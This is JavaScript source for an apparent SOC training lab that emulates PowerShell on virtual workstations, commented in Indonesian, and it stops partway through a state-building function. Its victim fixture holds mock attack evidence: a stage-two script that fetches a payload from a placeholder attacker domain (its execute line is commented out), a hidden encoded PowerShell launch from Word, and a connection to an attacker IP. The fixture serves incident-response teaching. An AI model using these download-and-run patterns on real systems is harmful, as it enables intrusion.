/* Mini PowerShell 5.1 untuk workstation SOC. Pipeline berbasis objek, variabel, ekspresi, filesystem virtual. ASCII only. */
let LAB = null;
/** Hubungkan mesin dengan data workstation: { EVENTS, HASH, DOM, IP, VID, EML1, DOCM_STRINGS, now, audit, localPnp } */
export function configurePs(api) { LAB = api; }
const L = () => LAB;
const esc = s => String(s).replace(/[&<>"]/g, c => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c]));
class PSError extends Error { constructor(msg, cat, id, target) { super(msg); this.cat = cat || "NotSpecified"; this.id = id || "RuntimeException"; this.target = target || ""; } }
const lc = s => String(s).toLowerCase();
const pad2 = n => String(n).padStart(2, "0");
const fmtDate = d => pad2(d.getUTCDate()) + "/" + pad2(d.getUTCMonth() + 1) + "/" + d.getUTCFullYear();
const fmtTime = d => { let h = d.getUTCHours(), ap = h >= 12 ? "PM" : "AM"; h = h % 12 || 12; return h + ":" + pad2(d.getUTCMinutes()) + " " + ap; };
const parseTs = s => { const m = /(\d+)\/(\d+)\/(\d+) (\d+):(\d+)(?::(\d+))?/.exec(s); return new Date(Date.UTC(+m[3], +m[2] - 1, +m[1], +m[4], +m[5], +(m[6] || 0))); };
const fakeHash = s => { let h = 5381, o = ""; for (let i = 0; i < 8; i++) { for (const c of s + i) h = ((h << 5) + h + c.charCodeAt(0)) >>> 0; o += h.toString(16).padStart(8, "0"); } return o; };
const wild = p => new RegExp("^" + String(p).replace(/[.+^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".") + "$", "i");

/* ---------- konversi nilai ---------- */
function toStr(v) {
  if (v == null) return ""; if (typeof v === "boolean") return v ? "True" : "False";
  if (Array.isArray(v)) return v.map(toStr).join(" ");
  if (typeof v === "object") { if (v.__sb != null) return "{" + v.__sb + "}"; return "@{" + Object.keys(v).filter(k => k[0] !== "_").map(k => k + "=" + toStr(v[k])).join("; ") + "}"; }
  return String(v);
}
const truthy = v => Array.isArray(v) ? v.length > 0 : !(v == null || v === false || v === 0 || v === "");
const unwrap = a => a.length === 1 ? a[0] : a.length === 0 ? null : a;
const asArr = v => v == null ? [] : Array.isArray(v) ? v : [v];
const isObj = v => v && typeof v === "object" && !Array.isArray(v);
function getMember(o, name) {
  if (Array.isArray(o)) { if (/^(count|length)$/i.test(name)) return o.length; return o.map(x => getMember(x, name)); }
  if (o == null) return null;
  if (typeof o === "string" && /^length$/i.test(name)) return o.length;
  if (isObj(o)) { const k = Object.keys(o).find(k => lc(k) === lc(name) && k[0] !== "_"); return k ? o[k] : null; }
  return null;
}
function callMethod(o, name, args) {
  const n = lc(name);
  if (typeof o === "string") {
    switch (n) { case "toupper": return o.toUpperCase(); case "tolower": return o.toLowerCase(); case "trim": return o.trim(); case "tostring": return o;
      case "contains": return o.toLowerCase().includes(lc(args[0])); case "startswith": return lc(o).startsWith(lc(args[0])); case "endswith": return lc(o).endsWith(lc(args[0]));
      case "replace": return o.split(args[0]).join(args[1]); case "split": return o.split(args[0]); case "substring": return o.substr(args[0], args[1] == null ? undefined : args[1]); case "indexof": return o.indexOf(args[0]); }
  }
  if (Array.isArray(o) && n === "contains") return o.some(x => lc(x) === lc(args[0]));
  if (n === "tostring") return toStr(o);
  throw new PSError("Method invocation failed because [" + (typeof o === "string" ? "System.String" : "System.Object") + "] does not contain a method named '" + name + "'.", "InvalidOperation", "MethodNotFound");
}

/* ---------- tokenizer dasar ---------- */
function splitTop(s, sep) {
  const out = []; let cur = "", d = 0, q = null;
  for (let i = 0; i < s.length; i++) { const c = s[i];
    if (q) { cur += c; if (c === q) { if (s[i + 1] === q) cur += s[++i]; else q = null; } continue; }
    if (c === "'" || c === '"') { q = c; cur += c; continue; }
    if ("({[".includes(c)) d++; else if (")}]".includes(c)) d--;
    if (d === 0 && c === sep) { if (sep === "|" && s[i + 1] === "|") { cur += "||"; i++; continue; } out.push(cur); cur = ""; continue; }
    cur += c; }
  out.push(cur); return out;
}
function splitArgs(s) {
  const out = []; let cur = "", d = 0, q = null;
  for (let i = 0; i < s.length; i++) { const c = s[i];
    if (q) { cur += c; if (c === q) { if (s[i + 1] === q) cur += s[++i]; else q = null; } continue; }
    if (c === "'" || c === '"') { q = c; cur += c; continue; }
    if ("({[".includes(c)) d++; else if (")}]".includes(c)) d--;
    if (d === 0 && /\s/.test(c)) { if (cur) out.push(cur); cur = ""; continue; }
    cur += c; }
  if (cur) out.push(cur); return out;
}
function matchClose(s, i) { const open = s[i], close = { "(": ")", "{": "}", "[": "]" }[open]; let d = 0, q = null; for (let j = i; j < s.length; j++) { const c = s[j]; if (q) { if (c === q) q = null; continue; } if (c === "'" || c === '"') { q = c; continue; } if (c === open) d++; else if (c === close) { d--; if (d === 0) return j; } } throw new PSError("Missing closing '" + close + "' in expression.", "ParserError", "MissingEndParenthesisInExpression"); }

/* ---------- evaluator ekspresi ---------- */
function interp(str, sc, cx) {
  let o = ""; for (let i = 0; i < str.length; i++) { const c = str[i];
    if (c === "`" && i + 1 < str.length) { const n = str[++i]; o += n === "n" ? "\n" : n === "t" ? "\t" : n; continue; }
    if (c === "$") { if (str[i + 1] === "(") { const j = matchClose(str, i + 1); o += toStr(unwrap(runStatements(str.slice(i + 2, j), sc, cx))); i = j; continue; }
      const m = /^\$((?:env:)?[A-Za-z_]\w*|_)/.exec(str.slice(i)); if (m) { o += toStr(getVar(m[1], sc, cx)); i += m[0].length - 1; continue; } }
    o += c; } return o;
}
function strLit(t, sc, cx) { const q = t[0], inner = t.slice(1, -1).split(q + q).join(q); return q === "'" ? inner : interp(inner, sc, cx); }
function getVar(name, sc, cx) {
  const n = lc(name);
  if (n === "_" || n === "psitem") return sc._; if (n === "true") return true; if (n === "false") return false; if (n === "null") return null;
  if (n.startsWith("env:")) { const e = cx.s.env[lc(n.slice(4))]; return e == null ? null : e; }
  if (n === "pwd") return cx.s.cwd; if (n === "psversiontable") return cx.s.psv; if (n === "pid") return 8820; if (n === "home") return cx.s.env.userprofile;
  const v = sc.vars[n]; return v === undefined ? null : v;
}
function evalExpr(src, sc, cx) { const P = { s: src.trim(), i: 0 }; const v = pOr(P, sc, cx); ws(P); if (P.i < P.s.length) throw new PSError("Unexpected token '" + P.s.slice(P.i).split(/\s/)[0] + "' in expression or statement.", "ParserError", "UnexpectedToken"); return v; }
const ws = P => { while (/\s/.test(P.s[P.i] || "")) P.i++; };
const peekOp = (P, names) => { ws(P); const m = /^-([a-z]+)\b/i.exec(P.s.slice(P.i)); if (m && names.includes(lc(m[1]))) return m[1].toLowerCase(); return null; };
function pOr(P, sc, cx) { let l = pAnd(P, sc, cx); for (;;) { const o = peekOp(P, ["or", "xor"]); if (!o) return l; P.i += o.length + 1; const r = pAnd(P, sc, cx); l = o === "or" ? (truthy(l) || truthy(r)) : (truthy(l) !== truthy(r)); } }
function pAnd(P, sc, cx) { let l = pNot(P, sc, cx); for (;;) { const o = peekOp(P, ["and"]); if (!o) return l; P.i += 4; const r = pNot(P, sc, cx); l = truthy(l) && truthy(r); } }
function pNot(P, sc, cx) { ws(P); if (peekOp(P, ["not"])) { P.i += 4; return !truthy(pNot(P, sc, cx)); } if (P.s[P.i] === "!") { P.i++; return !truthy(pNot(P, sc, cx)); } return pCmp(P, sc, cx); }
const CMP = ["eq", "ne", "gt", "ge", "lt", "le", "like", "notlike", "match", "notmatch", "contains", "notcontains", "in", "notin", "ceq", "ieq", "replace", "split", "join", "is"];
function pCmp(P, sc, cx) {
  let l = pArr(P, sc, cx);
  for (;;) { const o = peekOp(P, CMP); if (!o) return l; P.i += o.length + 1; const r = pArr(P, sc, cx); l = compare(o, l, r); }
}
function compare(o, l, r) {
  const one = (a, b) => {
    const num = x => typeof x === "number" || (typeof x === "string" && x.trim() !== "" && !isNaN(x));
    switch (o) {
      case "eq": case "ceq": case "ieq": return num(a) && num(b) ? +a === +b : lc(toStr(a)) === lc(toStr(b)); case "ne": return !(num(a) && num(b) ? +a === +b : lc(toStr(a)) === lc(toStr(b)));
      case "gt": return num(a) && num(b) ? +a > +b : toStr(a) > toStr(b); case "ge": return num(a) && num(b) ? +a >= +b : toStr(a) >= toStr(b);
      case "lt": return num(a) && num(b) ? +a < +b : toStr(a) < toStr(b); case "le": return num(a) && num(b) ? +a <= +b : toStr(a) <= toStr(b);
      case "like": return wild(toStr(b)).test(toStr(a)); case "notlike": return !wild(toStr(b)).test(toStr(a));
      case "match": return new RegExp(toStr(b), "i").test(toStr(a)); case "notmatch": return !new RegExp(toStr(b), "i").test(toStr(a));
    } return false; };
  if (o === "contains") return asArr(l).some(x => lc(toStr(x)) === lc(toStr(r))); if (o === "notcontains") return !asArr(l).some(x => lc(toStr(x)) === lc(toStr(r)));
  if (o === "in") return asArr(r).some(x => lc(toStr(x)) === lc(toStr(l))); if (o === "notin") return !asArr(r).some(x => lc(toStr(x)) === lc(toStr(l)));
  if (o === "replace") { const a = asArr(r); return toStr(l).replace(new RegExp(toStr(a[0]), "gi"), a[1] == null ? "" : toStr(a[1])); }
  if (o === "split") return toStr(l).split(new RegExp(toStr(r), "i")); if (o === "join") return asArr(l).map(toStr).join(toStr(r));
  if (o === "is") return true;
  if (Array.isArray(l)) return l.filter(x => one(x, r)); return one(l, r);
}
function pArr(P, sc, cx) { const first = pAdd(P, sc, cx); ws(P); if (P.s[P.i] !== ",") return first; const a = [first]; while (P.s[P.i] === ",") { P.i++; a.push(pAdd(P, sc, cx)); ws(P); } return a; }
function pAdd(P, sc, cx) {
  let l = pMul(P, sc, cx);
  for (;;) { ws(P); const c = P.s[P.i], n = P.s[P.i + 1]; if (c === "+" || (c === "-" && !/[a-z]/i.test(n || ""))) { P.i++; const r = pMul(P, sc, cx);
      if (c === "+") l = (typeof l === "number" && typeof r === "number") ? l + r : Array.isArray(l) ? l.concat(r) : (typeof l === "number" && !isNaN(r) && r !== "" ? l + +r : toStr(l) + toStr(r)); else l = +l - +r; } else return l; }
}
function pMul(P, sc, cx) { let l = pUn(P, sc, cx); for (;;) { ws(P); const c = P.s[P.i]; if (c === "*" || c === "/" || c === "%") { P.i++; const r = pUn(P, sc, cx); l = c === "*" ? (typeof l === "string" ? l.repeat(+r) : +l * +r) : c === "/" ? +l / +r : +l % +r; } else return l; } }
function pUn(P, sc, cx) { ws(P); if (P.s[P.i] === "-" && /[\d.$(]/.test(P.s[P.i + 1] || "")) { P.i++; return -pPost(P, sc, cx); } return pPost(P, sc, cx); }
function pPost(P, sc, cx) {
  let v = pPrim(P, sc, cx);
  for (;;) { const c = P.s[P.i];
    if (c === ".") { if (P.s[P.i + 1] === ".") { P.i += 2; const r = pPrim(P, sc, cx); const a = []; for (let k = +v; k <= +r; k++) a.push(k); v = a; continue; }
      const m = /^\.([A-Za-z_]\w*)/.exec(P.s.slice(P.i)); if (!m) return v; P.i += m[0].length;
      if (P.s[P.i] === "(") { const j = matchClose(P.s, P.i), inner = P.s.slice(P.i + 1, j).trim(); P.i = j + 1; const args = inner ? splitTop(inner, ",").map(a => evalExpr(a, sc, cx)) : []; v = callMethod(v, m[1], args); } else v = getMember(v, m[1]); continue; }
    if (c === "[") { const j = matchClose(P.s, P.i), idx = evalExpr(P.s.slice(P.i + 1, j), sc, cx); P.i = j + 1; v = Array.isArray(v) ? v[idx < 0 ? v.length + idx : idx] : (typeof v === "string" ? v[idx] : getMember(v, toStr(idx))); continue; }
    return v; }
}
function pPrim(P, sc, cx) {
  ws(P); const s = P.s, i = P.i, c = s[i];
  if (c === undefined) throw new PSError("Missing expression after operator.", "ParserError", "MissingExpression");
  if (c === "'" || c === '"') { let j = i + 1; for (; j < s.length; j++) { if (s[j] === c) { if (s[j + 1] === c) { j++; continue; } break; } if (c === '"' && s[j] === "`") j++; } if (j >= s.length) throw new PSError("The string is missing the terminator: " + c + ".", "ParserError", "TerminatorExpectedAtEndOfString"); P.i = j + 1; return strLit(s.slice(i, j + 1), sc, cx); }
  if (/[0-9]/.test(c)) { const m = /^\d+(\.\d+)?/.exec(s.slice(i)); P.i += m[0].length; return parseFloat(m[0]); }
  if (c === "$" && s[i + 1] === "(") { const j = matchClose(s, i + 1); P.i = j + 1; return unwrap(runStatements(s.slice(i + 2, j), sc, cx)); }
  if (c === "$") { const m = /^\$((?:env:)?[A-Za-z_]\w*|_)/.exec(s.slice(i)); if (!m) throw new PSError("Unexpected token '$'.", "ParserError", "UnexpectedToken"); P.i += m[0].length; return getVar(m[1], sc, cx); }
  if (c === "@" && s[i + 1] === "(") { const j = matchClose(s, i + 1); P.i = j + 1; return runStatements(s.slice(i + 2, j), sc, cx); }
  if (c === "@" && s[i + 1] === "{") { const j = matchClose(s, i + 1); P.i = j + 1; return parseHash(s.slice(i + 2, j), sc, cx); }
  if (c === "(") { const j = matchClose(s, i); P.i = j + 1; return unwrap(runStatements(s.slice(i + 1, j), sc, cx)); }
  if (c === "{") { const j = matchClose(s, i); P.i = j + 1; return { __sb: s.slice(i + 1, j).trim() }; }
  const m = /^[A-Za-z_][\w\-.\\:]*/.exec(s.slice(i)); if (m) { P.i += m[0].length; return m[0]; }
  throw new PSError("Unexpected token '" + c + "' in expression or statement.", "ParserError", "UnexpectedToken");
}
function parseHash(body, sc, cx) { const h = { __ht: 1 }; splitTop(body.replace(/\n/g, ";"), ";").forEach(p => { p = p.trim(); if (!p) return; const k = p.indexOf("="); if (k < 0) throw new PSError("Missing '=' operator after key in hash literal.", "ParserError", "MissingEqualsInHashLiteral"); h[p.slice(0, k).trim().replace(/^['"]|['"]$/g, "")] = evalExpr(p.slice(k + 1), sc, cx); }); return h; }

/* ---------- eksekusi ---------- */
function runStatements(src, sc, cx) {
  const out = []; splitTop(src.replace(/\r?\n/g, ";"), ";").forEach(st => {
    st = st.trim(); if (!st) return;
    const a = /^\$([A-Za-z_]\w*)\s*(\+?=)(?!=)\s*([\s\S]+)$/.exec(st);
    if (a) { const v = unwrap(runPipeline(a[3], sc, cx)); const k = lc(a[1]); sc.vars[k] = a[2] === "+=" ? (typeof v === "number" && typeof sc.vars[k] === "number" ? sc.vars[k] + v : asArr(sc.vars[k]).concat(asArr(v))) : v; return; }
    runPipeline(st, sc, cx).forEach(x => out.push(x)); }); return out;
}
function isExprStart(t) { return /^[$("'@\d{]/.test(t); }
function runPipeline(src, sc, cx) {
  const stages = splitTop(src, "|").map(s => s.trim()); let data = [];
  stages.forEach((st, i) => {
    if (!st) throw new PSError("An empty pipe element is not allowed.", "ParserError", "EmptyPipeElement");
    if (i === 0 && isExprStart(st) && !/^\{/.test(st)) { const v = evalExpr(st, sc, cx); data = Array.isArray(v) ? v : (v == null ? [] : [v]); return; }
    data = runCommand(st, data, sc, cx);
  }); return data;
}
const ALIAS = { ls: "get-childitem", dir: "get-childitem", gci: "get-childitem", cd: "set-location", sl: "set-location", chdir: "set-location", cat: "get-content", gc: "get-content", type: "get-content", pwd: "get-location", gl: "get-location",
  ps: "get-process", gps: "get-process", echo: "write-output", write: "write-output", cls: "clear-host", clear: "clear-host", select: "select-object", where: "where-object", "?": "where-object", foreach: "foreach-object", "%": "foreach-object",
  sort: "sort-object", measure: "measure-object", sls: "select-string", ft: "format-table", fl: "format-list", h: "get-history", history: "get-history", man: "get-help", help: "get-help", gcm: "get-command", gsv: "get-service", gwmi: "get-ciminstance", gcim: "get-ciminstance",
  iwr: "invoke-webrequest", curl: "invoke-webrequest", wget: "invoke-webrequest", rm: "remove-item", del: "remove-item", ri: "remove-item", kill: "stop-process", spps: "stop-process", gi: "get-item", gal: "get-alias", group: "group-object", gdr: "get-psdrive", ni: "new-item", "get-wmiobject": "get-ciminstance" };
const NATIVE = ["ipconfig", "netstat", "tasklist", "whoami", "hostname", "systeminfo", "nslookup", "ping", "ver", "exit", "findstr", "olevba"];

function runCommand(st, input, sc, cx) {
  const toks = splitArgs(st); let name = lc(toks[0]); name = ALIAS[name] || name; const def = CMD[name];
  const callTxt = st;
  try {
    if (!def) {
      if (NATIVE.includes(name)) { const r = NAT[name](toks.slice(1).map(t => (/^["']/.test(t) ? strLit(t, sc, cx) : t)), input, cx); return r == null ? [] : Array.isArray(r) ? r : [r]; }
      throw new PSError("The term '" + toks[0] + "' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and try again.", "ObjectNotFound", "CommandNotFoundException", toks[0]);
    }
    const a = { pos: [], n: {}, raw: toks.slice(1) };
    const val = t => { if (/^["']/.test(t)) return strLit(t, sc, cx); if (t[0] === "{") return { __sb: t.slice(1, -1).trim() }; if (/^\d/.test(t) && !/^\d+(\.\d+)?$/.test(t)) return t; if (/^\$[\w:]+[\\\/]/.test(t)) return interp(t, sc, cx); if (isExprStart(t)) return evalExpr(t, sc, cx); if (t.includes(",") && !/\s/.test(t)) return t.split(","); return t; };
    if (!def.rawArgs) {
      const names = (def.p || []).concat(def.sw || []).concat(["ErrorAction", "Verbose", "WhatIf", "Confirm"]);
      for (let k = 1; k < toks.length; k++) { const t = toks[k];
        const pm = /^-([A-Za-z]+):?$/.exec(t);
        if (pm && !/^-\d/.test(t)) { const hit = names.filter(x => lc(x) === lc(pm[1])).concat(names.filter(x => lc(x).startsWith(lc(pm[1])))); if (!hit.length) throw new PSError("A parameter cannot be found that matches parameter name '" + pm[1] + "'.", "InvalidArgument", "NamedParameterNotFound", t);
          const pn = hit[0]; if ((def.sw || []).includes(pn) || ["Verbose", "WhatIf", "Confirm"].includes(pn)) a.n[pn] = true; else { if (k + 1 >= toks.length) throw new PSError("Missing an argument for parameter '" + pn + "'. Specify a parameter of type '" + (pn === "Path" ? "System.String[]" : "System.Object") + "' and try again.", "InvalidArgument", "MissingArgument", t); a.n[pn] = val(toks[++k]); } }
        else a.pos.push(val(t)); }
    }
    const r = def.h(a, input, sc, cx); return r == null ? [] : Array.isArray(r) ? r : [r];
  } catch (e) { if (e instanceof PSError) { if (!e.call) e.call = callTxt; if (!e.cmd && e.cat !== "ParserError") e.cmd = (def && def.name) || toks[0]; } throw e; }
}

/* ---------- format output ---------- */
function visKeys(o) { return Object.keys(o).filter(k => k[0] !== "_"); }
function renderTable(cols, rows, width) {
  const w = cols.map((c, i) => Math.max(c.h.length, ...rows.map(r => r[i].length)));
  const total = () => w.reduce((a, b) => a + b, 0) + w.length - 1;
  if (total() > width) { const over = total() - width, li = w.length - 1; w[li] = Math.max(Math.min(w[li], 4), w[li] - over); }
  const cell = (s, i) => { const wi = w[i]; if (s.length > wi) s = wi > 3 ? s.slice(0, wi - 3) + "..." : s.slice(0, wi); return cols[i].r ? s.padStart(wi) : (i === cols.length - 1 ? s : s.padEnd(wi)); };
  const lines = [cols.map((c, i) => cell(c.h, i)).join(" "), cols.map((c, i) => cell("-".repeat(c.h.length), i)).join(" ")];
  rows.forEach(r => lines.push(r.map((s, i) => cell(s, i)).join(" "))); return "\n" + lines.map(x => x.replace(/\s+$/, "")).join("\n") + "\n";
}
function fmtTable(items, cx, props) {
  const f = items[0]; let cols;
  if (props) cols = props.map(p => ({ h: p.name, key: p.key, fn: p.fn, r: false }));
  else if (f.__view) cols = f.__view.map(v => ({ h: v[0], key: v[1], r: v[2] === "r" }));
  else cols = visKeys(f).map(k => ({ h: k, key: k, r: typeof f[k] === "number" }));
  const raw = items.map(o => cols.map(c => c.fn ? c.fn(o) : (typeof c.key === "function" ? c.key(o) : getMember(o, c.key))));
  if (props) cols.forEach((c, i) => { c.r = raw.length > 0 && raw.every(r => r[i] == null || typeof r[i] === "number"); });
  return renderTable(cols, raw.map(r => r.map(cellStr)), cx.cols);
}
function cellStr(v) {
  if (Array.isArray(v)) return "{" + v.map(x => isObj(x) ? toStr(x.Name != null ? x.Name : x.ProcessName != null ? x.ProcessName : "...") : toStr(x)).join(", ") + "}";
  return toStr(v);
}
function fmtList(items, cx, props) {
  const out = []; items.forEach(o => { const ks = props ? props.map(p => p.name) : visKeys(o); const w = Math.max(...ks.map(k => k.length)); out.push(""); ks.forEach(k => { const p = props && props.find(x => x.name === k); out.push(k.padEnd(w) + " : " + cellStr(p && p.fn ? p.fn(o) : o[k])); }); }); out.push(""); return out.join("\n") + "\n";
}
function fmtFs(items) {
  const g = {}; items.forEach(o => { (g[o._parent] ||= []).push(o); }); let out = "";
  Object.keys(g).forEach(d => { out += "\n    Directory: " + d + "\n\n" + "Mode".padEnd(21) + "LastWriteTime".padEnd(22) + "Length Name\n" + "----".padEnd(21) + "-------------".padEnd(22) + "------ ----\n";
    g[d].forEach(o => { out += o.Mode.padEnd(14) + o._lwt.padStart(20) + (o._isDir ? "" : String(o.Length)).padStart(15) + " " + o.Name + "\n"; }); });
  return out + "\n";
}
function formatOut(items, cx) {
  const parts = []; let i = 0;
  while (i < items.length) { const it = items[i];
    if (isObj(it) && it.__out != null) { parts.push(it.__out); i++; continue; }
    if (!isObj(it)) { parts.push(toStr(it)); i++; continue; }
    let j = i; const batch = []; while (j < items.length && isObj(items[j]) && items[j].__out == null) batch.push(items[j++]); i = j;
    if (batch[0].__ht) batch.forEach(h => parts.push(renderTable([{ h: "Name" }, { h: "Value" }], visKeys(h).map(k => [k, toStr(h[k])]), cx.cols)));
    else if (batch[0]._fs) parts.push(fmtFs(batch)); else if (batch[0].__view || visKeys(batch[0]).length <= 4) parts.push(fmtTable(batch, cx)); else parts.push(fmtList(batch, cx)); }
  return parts.join("\n").replace(/^\n+/, "\n");
}
function errText(e, st) {
  const call = e.call || ""; const name = e.cmd || ""; const tgt = e.target === "" ? name : e.target, tt = typeof tgt === "number" ? "Int32" : "String";
  const exc = /^PathNotFound/.test(e.id) ? "ItemNotFoundException" : /^NoProcessFound/.test(e.id) ? "ProcessCommandException" : /^NamedParameterNotFound|^MissingArgument|^MissingMandatory/.test(e.id) ? "ParameterBindingException" : /^WebCmdlet/.test(e.id) ? "WebException" : e.id.includes(",") ? "RuntimeException" : e.id;
  const notFound = e.id === "CommandNotFoundException";
  let t = (name ? name + " : " : "") + e.message + "\nAt line:1 char:1\n+ " + call + "\n+ " + "~".repeat(Math.max(1, Math.min((notFound ? String(name).length : call.length), 60))) + "\n    + CategoryInfo          : " + e.cat + ": (" + toStr(tgt) + ":" + tt + ") [" + (notFound ? "" : name) + "], " + exc + "\n    + FullyQualifiedErrorId : " + e.id + "\n";
  if (e.cat === "ParserError") t = e.message + "\nAt line:1 char:1\n+ " + call + "\n+ ~~~~\n    + CategoryInfo          : ParserError: (:) [], ParseException\n    + FullyQualifiedErrorId : " + e.id + "\n";
  return t;
}

/* ---------- filesystem virtual ---------- */
function mkFs(files) {
  const fs = {}; const key = p => lc(p).replace(/\\+$/, "");
  const ensureDir = (p, t) => { const parts = p.split("\\"); for (let i = 1; i <= parts.length; i++) { const cur = parts.slice(0, i).join("\\"); if (!fs[key(cur)]) fs[key(cur)] = { name: parts[i - 1], path: cur, d: true, time: t || "20/11/2026 09:00" }; } };
  files.forEach(f => { ensureDir(f.p.split("\\").slice(0, -1).join("\\"), f.time); if (f.dir) ensureDir(f.p, f.time); else { const nm = f.p.split("\\").pop(); fs[key(f.p)] = { name: nm, path: f.p, t: f.t || "", size: f.size != null ? f.size : (f.t || "").length, time: f.time || "20/11/2026 09:00", bin: !!f.bin, hash: f.hash }; } });
  return { fs, key, get: p => fs[key(p)], kids: p => Object.values(fs).filter(e => { const par = e.path.split("\\").slice(0, -1).join("\\"); return key(par) === key(p) && e.path.includes("\\"); }), del: p => { Object.keys(fs).filter(k => k === key(p) || k.startsWith(key(p) + "\\")).forEach(k => delete fs[k]); } };
}
function winPath(cwd, p, env) {
  p = toStr(p).replace(/\//g, "\\"); if (p === "~" || p.startsWith("~\\")) p = env.userprofile + p.slice(1);
  if (!/^[a-z]:/i.test(p)) p = cwd + "\\" + p; const out = []; p.split("\\").forEach((s, i) => { if (i === 0) { out.push(s.toUpperCase()); return; } if (!s || s === ".") return; if (s === "..") { if (out.length > 1) out.pop(); } else out.push(s); });
  return out.length === 1 ? out[0] + "\\" : out.join("\\");
}
function fsObj(e, fsx) { const d = parseTs(e.time); return { Mode: e.d ? "d-----" : "-a----", Name: e.name, Length: e.d ? null : e.size, LastWriteTime: e.time, _lwt: fmtDate(d) + " " + fmtTime(d).padStart(9), _fs: 1, _isDir: !!e.d, _parent: (p => p.length === 2 ? p + "\\" : p)(e.path.split("\\").slice(0, -1).join("\\") || e.path), _path: e.path, FullName: e.path, __view: null }; }
const pathNF = (p, c) => new PSError("Cannot find path '" + p + "' because it does not exist.", "ObjectNotFound", "PathNotFound,Microsoft.PowerShell.Commands." + c + "Command", p);

/* ---------- sesi per mesin ---------- */
function buildState(m) {
  const vic = m.id === "vic", user = m.acct.split("\\")[1], home = "C:\\Users\\" + user, D = L();
  const hashDocm = D.HASH;
  const files = vic ? [
    { p: home + "\\Desktop", dir: 1 }, { p: home + "\\Documents\\Q3-budget.xlsx", bin: 1, size: 18344, time: "18/11/2026 16:20", t: "PK.. [biner]" }, { p: home + "\\Documents\\notulen.txt", t: "Notulen rapat koordinasi minggu lalu.\nAgenda: arsip Q3, migrasi server.", time: "19/11/2026 11:00" },
    { p: home + "\\Downloads\\surat_panggilan_kejari.docm", bin: 1, size: 48213, time: "23/11/2026 10:58", t: "PK.. [dokumen Office berisi makro - biner]", hash: hashDocm },
    { p: home + "\\Downloads\\laporan_q3.pdf", bin: 1, size: 214880, time: "20/11/2026 14:10", t: "%PDF-1.7 [biner]" }, { p: home + "\\Downloads\\catatan.txt", t: "belanja ATK, jadwal printer", time: "18/11/2026 09:00" },
    { p: home + "\\AppData\\Local\\Temp\\w32upd.ps1", time: "23/11/2026 11:02", t: "# stage2 (dipulihkan untuk analisis)\n$u = 'http://" + D.DOM + "/payload.bin'\n$c = New-Object Net.WebClient\n# IEX $c.DownloadString($u)   <- dinonaktifkan di salinan lab\n$srv = '" + D.IP + "'; $port = 443" },
    { p: "C:\\Users\\soc.analyst\\Documents", dir: 1 }, { p: "C:\\Windows\\System32", dir: 1 }, { p: "C:\\Program Files", dir: 1 }
  ] : [
    { p: home + "\\Desktop", dir: 1 }, { p: home + "\\Documents\\IR-notes.txt", t: "Catatan IR INC-2026-1201-003\n- pelapor: Bayu Firmansyah\n- host: SLN-LT-0231", time: "23/11/2026 11:10" }, { p: home + "\\Downloads", dir: 1 },
    { p: "C:\\IR\\evidence\\reported_msg001.eml", t: D.EML1, time: "23/11/2026 11:12" },
    { p: "C:\\IR\\evidence\\surat_panggilan_kejari.docm", bin: 1, size: 48213, time: "23/11/2026 11:12", t: "PK.. [dokumen Office berisi makro - biner. Gunakan olevba]", hash: hashDocm },
    { p: "C:\\IR\\evidence\\README.txt", time: "23/11/2026 11:12", t: "INC-2026-1201-003 - bukti\n- reported_msg001.eml      : email yang dilaporkan Bayu\n- surat_panggilan_kejari.docm : lampiran (JANGAN dibuka di Word)\n\nLangkah: Get-FileHash, olevba <file>, lalu Enter-PSSession SLN-LT-0231 untuk triase laptop korban." },
    { p: "C:\\Windows\\System32", dir: 1 }, { p: "C:\\Program Files", dir: 1 }
  ];
  const procBase = (id, n, cpu, ws, path, cmd, ppid) => ({ Name: n, Id: id, ProcessName: n, CPU: cpu, WS: ws, Handles: 100 + (id % 400), NPM: id % 30, PM: Math.round(ws * 0.6), SI: id < 800 ? 0 : 1, Path: path, CommandLine: cmd || path, ParentProcessId: ppid || 4 });
  const procs = [procBase(4, "System", 12.4, 140, null), procBase(552, "smss", 0.1, 1200, "C:\\Windows\\System32\\smss.exe"), procBase(780, "lsass", 21.7, 14200, "C:\\Windows\\System32\\lsass.exe"), procBase(980, "svchost", 6.8, 22600, "C:\\Windows\\System32\\svchost.exe", "svchost.exe -k netsvcs"),
    procBase(vic ? 3120 : 2210, "explorer", 40.2, 98300, "C:\\Windows\\explorer.exe", "C:\\Windows\\explorer.exe"), procBase(vic ? 5012 : 3380, "chrome", 88.9, 210400, "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe --type=browser", vic ? 3120 : 2210),
    procBase(8820, "powershell", 0.4, 62000, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe", vic ? 3120 : 2210)];
  if (vic) { procs.push(procBase(6288, "WINWORD", 12.2, 76000, "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "WINWORD.EXE \"" + home + "\\Downloads\\surat_panggilan_kejari.docm\"", 3120));
    procs.push(procBase(4412, "powershell", 3.9, 48200, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4A...", 6288)); } else procs.push(procBase(5120, "OUTLOOK", 30.1, 120400, "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "OUTLOOK.EXE", 2210));
  procs.sort((a, b) => a.ProcessName.localeCompare(b.ProcessName));
  const conns = [{ LocalAddress: "0.0.0.0", LocalPort: 135, RemoteAddress: "0.0.0.0", RemotePort: 0, State: "Listen", OwningProcess: 980 }, { LocalAddress: vic ? "10.20.4.31" : "10.20.1.15", LocalPort: 51820, RemoteAddress: "10.20.1.5", RemotePort: 443, State: "Established", OwningProcess: vic ? 5012 : 3380 }];
  if (vic) conns.push({ LocalAddress: "10.20.4.31", LocalPort: 51822, RemoteAddress: D.IP, RemotePort: 443, State: "Established", OwningProcess: 4412 });
  const dns = [{ Entry: "web.whatsapp.example", Name: "web.whatsapp.example", Type: "A", TimeToLive: 120, Data: "198.51.100.10" }, { Entry: "mail.samudra-logistik.example", Name: "mail.samudra-logistik.example", Type: "A", TimeToLive: 300, Data: "10.20.1.5" }];
  if (vic) dns.unshift({ Entry: D.DOM, Name: D.DOM, Type: "A", TimeToLive: 44, Data: D.IP });
